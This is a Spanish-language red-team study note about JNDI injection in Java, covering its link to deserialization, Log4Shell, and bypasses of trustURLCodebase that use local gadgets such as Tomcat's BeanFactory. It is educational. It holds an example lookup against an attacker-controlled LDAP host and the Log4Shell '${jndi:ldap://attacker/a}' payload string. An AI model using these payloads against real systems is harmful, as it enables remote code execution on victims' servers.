---
tags:
  - Web/Red-Team
  - Deserializacion
Descripción: "JNDI como sink universal de RCE en Java: cómo lookup carga una factory remota, su relación con la deserialización y por qué trustURLCodebase=false no cierra la puerta"
Fecha de actualización: 2026-12-03
Nota previa: "[[04 - TemplatesImpl y la ejecución de bytecode]]"
Nota siguiente: "[[06 - Formatos no nativos - Jackson, Fastjson, XStream y SnakeYAML]]"
Area: "[[Deserialización avanzada.base|Deserialización avanzada]]"
---
---

JNDI es el sink de RCE más universal de Java y está íntimamente ligado a la deserialización: muchas cadenas de gadgets terminan en un `lookup()`, y un servidor LDAP malicioso puede devolver justamente un objeto serializado que reactiva `ObjectInputStream`. Entenderlo bien es lo que conecta la deserialización con Log4Shell —el mismo mecanismo— y explica por qué <mark style="background: #FFB86CA6;">una JVM "parcheada" sigue siendo explotable si hay el gadget local adecuado</mark>.

# Qué es JNDI y por qué es un sink

`JNDI` (Java Naming and Directory Interface) es la API con la que una app resuelve nombres contra servicios de directorio: RMI, LDAP, DNS, CORBA. La operación clave es `InitialContext.lookup(nombre)`. El peligro está en una característica de diseño: <mark style="background: #ADCCFFA6;">si el servicio de directorio devuelve una `Reference` que apunta a una *factory* remota (`javaCodeBase` + `javaFactory`), el cliente JNDI descarga esa clase y la instancia</mark> para construir el objeto. Es decir, el servidor al que preguntas puede decirte "para construir esto, baja esta clase de aquí y ejecútala".

Si el atacante controla el **nombre** que se pasa a `lookup()`, apunta a su propio servidor LDAP/RMI y éste responde con una factory maliciosa → RCE en el cliente.

```java
// Sink: el nombre viene (directa o indirectamente) del atacante
ctx.lookup("ldap://attacker.oastify.com:1389/Exploit");
```

# El puente con la deserialización

JNDI no es un tema aparte: es la cola de muchas cadenas. Dos conexiones concretas:

- **Un gadget que llama a `lookup`.** `com.sun.rowset.JdbcRowSetImpl` tiene un `dataSourceName` que al invocar `getDatabaseMetaData()`/`connect()` hace `InitialContext().lookup(dataSourceName)`. Si controlas esa propiedad (vía Jackson/Fastjson polimórfico, ver [[06 - Formatos no nativos - Jackson, Fastjson, XStream y SnakeYAML]]), tienes JNDI injection sin necesidad de Commons-Collections.
- **El LDAP devuelve un objeto serializado.** En vez de una factory remota, el servidor malicioso puede responder con un `javaSerializedData`: un objeto Java serializado que el cliente **deserializa** con `ObjectInputStream` → vuelta a empezar con una cadena de gadgets local. Por eso `marshalsec` levanta servidores LDAP/RMI que sirven cualquiera de las dos cosas.

# Log4Shell: el mismo mecanismo, a escala planetaria

`CVE-2021-44228` (Log4Shell, CVSS 10.0) es JNDI injection empaquetada en una librería de logging. Log4j2 resolvía *lookups* dentro de los mensajes: registrar la cadena `${jndi:ldap://attacker/a}` hacía que log4j ejecutara `ctx.lookup("ldap://attacker/a")`. Como los mensajes de log suelen venir de input del usuario (un `User-Agent`, un campo de formulario), bastaba enviar esa cadena para disparar el sink. <mark style="background: #FF5582A6;">No era un bug nuevo de deserialización: era el sink JNDI de siempre, alcanzable desde cualquier dato que acabara en un log</mark>.

# La mitigación y por qué no basta

Oracle restringió la carga de código remoto por defecto en dos pasos:

- **RMI**: `com.sun.jndi.rmi.object.trustURLCodebase = false` por defecto desde **JDK 8u121** (JDK-8164268).
- **LDAP**: `com.sun.jndi.ldap.object.trustURLCodebase = false` por defecto desde **JDK 8u191** (JDK-8202613) — y los equivalentes en 7u201, 11.0.1.

Con eso, el cliente ya **no descarga una factory remota**. Parecería el fin del ataque, pero no lo es:

<mark style="background: #8000E1A6;">El atacante deja de servir una clase remota y pasa a usar gadgets ya presentes en el `classpath` de la víctima</mark>. Dos vías clásicas que sobreviven a `trustURLCodebase=false`:

- **`org.apache.naming.factory.BeanFactory` (Tomcat).** El LDAP devuelve una `Reference` a esta factory local (no remota, así que se permite) con una propiedad que contiene una expresión EL o un comando vía `javax.el`. Se instancia en el cliente y evalúa → RCE. Es la técnica que mantuvo Log4Shell explotable en JDK parcheados.
- **Objeto serializado (`javaSerializedData`).** Si hay una cadena de gadgets de deserialización en el `classpath`, el LDAP responde con ella y el cliente la deserializa.

> [!warning]+ El error de concluir "parcheado = seguro"
> Que la JVM sea 8u191+ solo bloquea la **codebase remota**. Si la app tiene Tomcat (`BeanFactory`) o cualquier cadena de deserialización en el `classpath`, JNDI injection sigue dando RCE. La pregunta correcta no es "¿qué JDK?", sino "¿qué gadgets locales hay?".

> [!info]+ 2026 — dónde sigue vivo
> Log4Shell está parcheado en todas partes, pero el patrón **JNDI + gadget local** persiste en cualquier `lookup()` con nombre controlable (configuraciones JMX, `DataSource` inyectables, parsers que resuelven `${...}`). Tratar `InitialContext.lookup(entrada_usuario)` como un sink de RCE equivalente a `Runtime.exec`.

> [!info]+ Fuentes
> Mecánica JNDI/RMI/LDAP y bypass con factory local: [«A Journey from JNDI/LDAP Manipulation to RCE», Muñoz & Mirosh, Black Hat 2016](https://www.blackhat.com/docs/us-16/materials/us-16-Munoz-A-Journey-From-JNDI-LDAP-Manipulation-To-RCE.pdf). Cambios de `trustURLCodebase`: notas de versión del JDK (JDK-8164268, JDK-8202613). Log4Shell: [CVE-2021-44228](https://nvd.nist.gov/vuln/detail/CVE-2021-44228) y el aviso de Apache Logging. Servidores maliciosos: [mbechler/marshalsec](https://github.com/mbechler/marshalsec).
